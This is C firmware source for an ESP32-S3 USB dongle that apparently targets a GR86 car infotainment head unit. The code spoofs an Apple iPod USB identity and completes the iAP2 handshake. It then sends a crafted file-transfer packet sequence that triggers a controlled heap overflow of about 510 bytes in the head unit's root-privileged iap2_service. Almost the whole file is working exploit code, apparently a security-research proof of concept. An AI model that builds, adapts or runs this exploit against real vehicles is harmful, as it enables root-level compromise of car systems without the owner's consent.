/*
 * main.c — GR86 A14 spoofed-iPhone (ESP32-S3 / LilyGo T-Dongle S3)
 *
 * Presents USB VID 05ac (iPod) with an iAP2 vendor interface, performs the
 * iAP2 link handshake, then fires the F1 file-transfer heap overflow
 * (dsmedia/06-f1-proof.md) against the head unit's iap2_service (root).
 *
 * Build: ESP-IDF 5.x, esp_tinyusb. `idf.py build flash monitor`.
 */
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "tinyusb.h"
#include "tusb.h"
#include "usb_descriptors.h"
#include "iap2.h"

static const char *TAG = "iap2";

/* ---------------- tunables ---------------- */
/* F1 trigger: SETUP(expected) + 2x 1-byte DATA + final DATA(expected).
 * Keep expected <= the negotiated link maxPayloadLen (default 1000). */
#define TRIGGER_EXPECTED     0x200   /* 512 -> ~510-byte controlled overflow */
#define TRIGGER_FILL_BYTE    0x41

/* ---------------- link state ---------------- */
typedef enum {
    ST_IDLE = 0,        /* waiting for SYN */
    ST_SYNACK_SENT,     /* sent SYN-ACK, waiting for ACK */
    ST_UP,              /* link up */
    ST_DONE,            /* trigger sent */
} state_t;

static state_t s_state = ST_IDLE;
static uint8_t s_seq = 0;

static uint8_t s_tx[9 + 0x1000 + 16 + 1];  /* max link packet buffer */

/* ---------------- rx frame assembly ---------------- */
#define RX_BUF_SIZE 2048
static uint8_t s_rx[RX_BUF_SIZE];
static size_t  s_rx_len = 0;

/* ---------------- helpers ---------------- */

static void send_packet(uint8_t control, uint8_t type, uint8_t session,
                        const uint8_t *payload, size_t plen)
{
    size_t n = iap2_packet(s_tx, control, type, s_seq++, session, payload, plen);
    if (tud_vendor_write(s_tx, n) < n) {
        ESP_LOGW(TAG, "tx fifo full, dropped %u bytes", (unsigned)n);
    }
    tud_vendor_write_flush();
}

static void send_synack(void)
{
    uint8_t syn[64];
    size_t n = iap2_syn_payload(syn);
    ESP_LOGI(TAG, "SYN received -> sending SYN-ACK");
    send_packet(IAP2_CTRL_SYNACK, 0x00, IAP2_SESS_DEVICE, syn, n);
    s_state = ST_SYNACK_SENT;
}

static void send_trigger(void)
{
    ESP_LOGI(TAG, "link up -> firing F1 trigger (expected=0x%x)", TRIGGER_EXPECTED);

    /* 1) SETUP */
    size_t n = iap2_ft_setup(s_tx + 9, 1, TRIGGER_EXPECTED);
    send_packet(IAP2_CTRL_DATA, 0x00, IAP2_SESS_FILETRANSFER, s_tx + 9, n);
    vTaskDelay(pdMS_TO_TICKS(20));

    /* 2) two 1-byte DATA chunks (each re-mallocs the ft buffer; counter goes stale) */
    uint8_t one = TRIGGER_FILL_BYTE;
    n = iap2_ft_data(s_tx + 9, 1, &one, 1);
    send_packet(IAP2_CTRL_DATA, 0x00, IAP2_SESS_FILETRANSFER, s_tx + 9, n);
    vTaskDelay(pdMS_TO_TICKS(20));
    send_packet(IAP2_CTRL_DATA, 0x00, IAP2_SESS_FILETRANSFER, s_tx + 9, n);
    vTaskDelay(pdMS_TO_TICKS(20));

    /* 3) final DATA(expected) -> memcpy(buf+2, data, expected-2) into a 1-byte chunk */
    s_tx[9 + 0] = 1;                 /* buffer id */
    s_tx[9 + 1] = IAP2_FT_DATA;      /* type DATA */
    memset(s_tx + 9 + 2, TRIGGER_FILL_BYTE, TRIGGER_EXPECTED);
    send_packet(IAP2_CTRL_DATA, 0x00, IAP2_SESS_FILETRANSFER, s_tx + 9, 2 + TRIGGER_EXPECTED);

    ESP_LOGI(TAG, "F1 trigger sent (overflow in iap2_service, root)");
    s_state = ST_DONE;
}

/* parse a single complete link packet from s_rx; returns its length or 0 */
static size_t parse_packet(void)
{
    if (s_rx_len < 9) return 0;
    if (s_rx[0] != 0xFF || s_rx[1] != 0x5A) {
        /* resync: drop one byte */
        memmove(s_rx, s_rx + 1, --s_rx_len);
        return 0;
    }
    uint16_t len = ((uint16_t)s_rx[2] << 8) | s_rx[3];
    if (len < 9 || len > RX_BUF_SIZE) {
        memmove(s_rx, s_rx + 1, --s_rx_len);
        return 0;
    }
    if (s_rx_len < len) return 0;   /* incomplete */
    /* verify header checksum (sum of [0..7] + [8] == 0) */
    uint8_t sum = 0;
    for (int i = 0; i < 9; i++) sum = (uint8_t)(sum + s_rx[i]);
    if (sum != 0) {
        memmove(s_rx, s_rx + 1, --s_rx_len);
        return 0;
    }
    return len;
}

static void handle_packet(const uint8_t *pkt, size_t len)
{
    if (len < 9) return;
    uint8_t control = pkt[4];
    switch (s_state) {
    case ST_IDLE:
        if (control == IAP2_CTRL_SYN) {
            send_synack();
        }
        break;
    case ST_SYNACK_SENT:
        if (control == IAP2_CTRL_ACK) {
            send_trigger();
        }
        break;
    default:
        break;
    }
}

/* ---------------- TinyUSB vendor callback ---------------- */

void tud_vendor_rx_cb(uint8_t itf)
{
    (void)itf;
    uint8_t tmp[512];
    uint32_t n = tud_vendor_read(tmp, sizeof(tmp));
    for (uint32_t i = 0; i < n; i++) {
        if (s_rx_len < RX_BUF_SIZE) {
            s_rx[s_rx_len++] = tmp[i];
        }
    }
    /* drain complete frames */
    size_t plen;
    while ((plen = parse_packet()) > 0) {
        uint8_t pkt[RX_BUF_SIZE];
        memcpy(pkt, s_rx, plen);
        memmove(s_rx, s_rx + plen, s_rx_len - plen);
        s_rx_len -= plen;
        handle_packet(pkt, plen);
    }
}

/* ---------------- app ---------------- */

void app_main(void)
{
    ESP_LOGI(TAG, "GR86 A14 spoofed-iPhone starting");

    const tinyusb_config_t cfg = {
        .device_descriptor        = (const tusb_desc_device_t *)iap2_desc_device,
        .string_descriptor        = iap2_desc_strings,
        .string_descriptor_count  = IAP2_DESC_STRING_COUNT,
        .external_phy             = false,
        .configuration_descriptor = iap2_desc_configuration,
    };
    ESP_ERROR_CHECK(tinyusb_driver_install(&cfg));
    ESP_LOGI(TAG, "USB up as 05ac:12a8 (iPod) — waiting for iAP2 SYN");

    while (1) {
        if (tud_vendor_available() > 0) {
            /* handled in rx_cb; nothing extra */
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}
